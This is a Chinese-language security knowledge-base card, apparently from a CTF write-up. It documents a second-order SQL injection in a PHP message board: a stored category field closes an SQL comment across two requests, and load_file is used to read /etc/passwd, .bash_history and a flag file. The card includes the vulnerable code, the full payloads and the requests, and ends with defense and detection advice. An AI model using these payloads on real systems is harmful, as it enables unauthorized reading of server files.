---
id: web-generic-sqli-board-category-second-order-comment-split-loadfile
title: board/comment 二次注入：category 经 addslashes 入库后，评论时原样读出拼进 comment 的 INSERT；category 存 `/*`、评论 content 填 `*/#` 跨请求闭合注释，content=(select load_file(...)) 回显读文件
type: scenario
domain: web
path: web/generic/sqli
technique: board-comment-second-order-category-comment-split-loadfile
tags:
- php
- sqli
- second-order
- mysql
- addslashes
- load-file
- comment-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1437
  verified_at: '2026-12-20T19:35:41+08:00'
  notes: 已对照原文与 write_do.php 源码截图核对：write 分支对 category 做 addslashes 入库、comment 分支读回 category 不转义直接拼 insert、content 做 addslashes、跨请求 /* 与 */# 闭合注释、load_file 读 /etc/passwd、.bash_history、.DS_Store 定位 flag 均一致；flag 与部署细节未入卡；未实际复现
url: /docs/web/generic/sqli/web-generic-sqli-board-category-second-order-comment-split-loadfile/
draft: false
kb_aliases:
- board category 二次注入
- 评论区二次注入
- 跨请求注释闭合 /* */#
- load_file 读 .bash_history
- addslashes 后二次注入
- insert select load_file 二次注入
---

## 一句话结论

`write_do.php` 的 `write` 分支把 `category` 经 `addslashes` 后写入 board；`comment` 分支从 board 读出 `category` 后不再转义，直接拼进 `insert into comment set category = '$category', content = '$content', bo_id = '$bo_id'`（只有 `content` 做了 addslashes）。在 board 的 category 存入 `', content=(select load_file('//etc/passwd')),/*` 打开注释，再发一条 content 为 `*/#` 的评论把注释闭合、`#` 注释掉剩余 SQL，即可把任意表达式写进 comment.content 并在评论页回显，实现二次注入 + `load_file` 任意文件读取（依次读 /etc/passwd、.bash_history、.DS_Store，定位并读取 flag 文件）。

## 原理

- **第一段（写入、看似安全）**：`write` 分支 `$category = addslashes($_POST['category'])` 后 `insert into board set category = '$category', ...`。`addslashes` 把 `'` 变成 `\'`，在 MySQL 字符串字面量里 `\'` 会被还原为 `'` 存储——入库后的 category 原始单引号与注释符一字不少。
- **第二段（读出、信任数据库）**：`comment` 分支先 `select category from board where id='$bo_id'`，`$category = mysql_fetch_array($result)['category']` 之后没有转义，直接 `insert into comment set category = '$category', content = '$content', bo_id = '$bo_id'`。数据库带来的引号重新获得 SQL 语法意义 → 二次注入。
- **跨请求注释闭合**：stored category 以 `'` 闭合 `category = '`，接 `, content=<表达式>` 给 INSERT 追加 SET 项；末尾 `/*` 打开块注释吞掉后面不可控的 `', content='...', bo_id='...'`。第二条评论的 content 填 `*/#`（addslashes 不影响 `*`、`/`、`#`）：`*/` 关闭前一个注释，`#` 把该行余下 SQL 注释到行尾（该 SQL 字符串无换行）。最终语句形如 `insert into comment set category = '', content=user(),/*', content='*/#', bo_id='1'` → 只执行 `insert into comment set category='', content=user()`。
- **回显通道**：评论内容显示在 comment 页面（“留言”栏），把 `content=<表达式>` 换成 `content=(select load_file(...))` 即回显文件内容；二进制文件用 `hex(load_file(...))` 再转 ASCII。
- **信息收集链**：`load_file('//etc/passwd')` 找到 www 用户 → `load_file('//home/www/.bash_history')` 看到部署命令（`cd /tmp/; unzip html.zip; rm -f html.zip; cp -r html /var/www/; cd /var/www/html/; rm -f .DS_Store; service apache2 start`）→ `hex(load_file('//tmp/html/.DS_Store'))` 中可见 `flag_xxxx.php` 等文件名 → 读取该 flag 文件。

## 触发条件

- 存在“入库转义、出库不转义再拼接”的二次注入点（本例：board.category → comment 的 INSERT）。
- 评论 content 回显在页面，或存在其它布尔/时间/报错回显通道。
- MySQL 账号有 `FILE` 权限且 `secure_file_priv` 为空（`load_file` 可用）；目标文件对 MySQL 用户可读。
- 有第二个用户可控字段（本例 content）用于闭合注释。
- 源码经 git 泄露等方式可见时更易确认表结构与语句写法。

## 利用步骤

1. 从 git 泄露（`.git` 目录）等拿到 `write_do.php`，对比 `write` / `comment` 两分支对 `category` 的处理差异。
2. 发帖（`do=write`），category 填 `', content=(select load_file('//etc/passwd')),/*`，title/content 随意；记下帖子 id。
3. 对该帖子发评论（`do=comment`），bo_id=帖子 id，content 填 `*/#` 触发注释闭合。
4. 打开评论页读取结果（/etc/passwd 内容出现在留言栏）。用同样方法读 `/home/www/.bash_history`，从部署命令确认部署路径与 `/tmp/html/`。
5. `hex(load_file('//tmp/html/.DS_Store'))` 取十六进制转 ASCII，得到目录内文件名（含 flag 文件名）。
6. `hex(load_file('//var/www/html/<flag 文件名>'))` 读出 flag。

## PoC

```php
// write_do.php（节选）
case 'write':
    $category = addslashes($_POST['category']);   // 入库时转义
    $title = addslashes($_POST['title']);
    $content = addslashes($_POST['content']);
    $sql = "insert into board set category = '$category', title = '$title', content = '$content'";
    mysql_query($sql);
    break;
case 'comment':
    $bo_id = addslashes($_POST['bo_id']);
    $sql = "select category from board where id='$bo_id'";
    $result = mysql_query($sql);
    if(mysql_num_rows($result) > 0){
        $category = mysql_fetch_array($result)['category'];   // 读回后不转义
        $content = addslashes($_POST['content']);
        $sql = "insert into comment set category = '$category', content = '$content', bo_id = '$bo_id'";
        mysql_query($sql);
    }
    break;
```

```text
# 1) 发帖：category 存入打开注释的片段（addslashes 后入库仍还原为原始单引号）
POST /write_do.php?do=write
category=', content=(select load_file('//etc/passwd')),/*   &title=aa&content=aa

# 2) 评论触发：content = */#  关闭注释并注释掉剩余 SQL
POST /write_do.php?do=comment
bo_id=<帖子id>&content=*/#

# 拼出的 SQL（评论时）
insert into comment set category = '', content=(select load_file('//etc/passwd')),/*', content='*/#', bo_id='1'
```

```text
# 3) 依次读文件（每轮：新发一帖存 payload，再发一条 content=*/# 的评论）
', content=(select load_file('//home/www/.bash_history')),/*      -> 评论页回显部署命令
', content=(select hex(load_file('//tmp/html/.DS_Store'))),/*     -> 十六进制转 ASCII 得文件名
', content=(select hex(load_file('//var/www/html/<flag文件>'))),/* -> 转 ASCII 得 flag
```

## 变体与关联

- 变体：无回显时把 `content=` 表达式换布尔/时间盲注；无 `load_file` 权限时改 UNION/报错注入或堆叠写文件。
- 变体：不依赖块注释时可用 `-- `（MySQL 后需空格）或 `#` 直接截断后续 SQL；本条要跨两条输入，所以把 `/*` 放 stored 字段、`*/#` 放下一次输入。
- 关联：[[web-generic-sqli-second-order-injection]]（通用二次注入原理）；[[web-generic-sqli-escape-before-urldecode-second-order-encoding]]（转义/解码顺序导致的二次注入）。
- 关联（读文件/侦察）：[[pentest-recon-ds-store-directory-listing-disclosure]]（.DS_Store 泄漏文件名）。

## 检测与防御

- 防御：所有 SQL 参数化（含从数据库读出的值）；category 这类分类字段用白名单；页面输出做 HTML 转义防回显泄露。
- MySQL 侧：`secure_file_priv` 限制目录、不给 Web 数据库账号 `FILE` 权限。
- 部署侧：不把 `.git`、`.DS_Store`、`.bash_history` 留在 Web 根内，禁止 Web 访问 `.git`。
- 检测：同一账号短时间内重复提交带 `/*`、`*/#` 的 category/评论；SQL 日志出现注释符；评论表 content 出现文件内容。
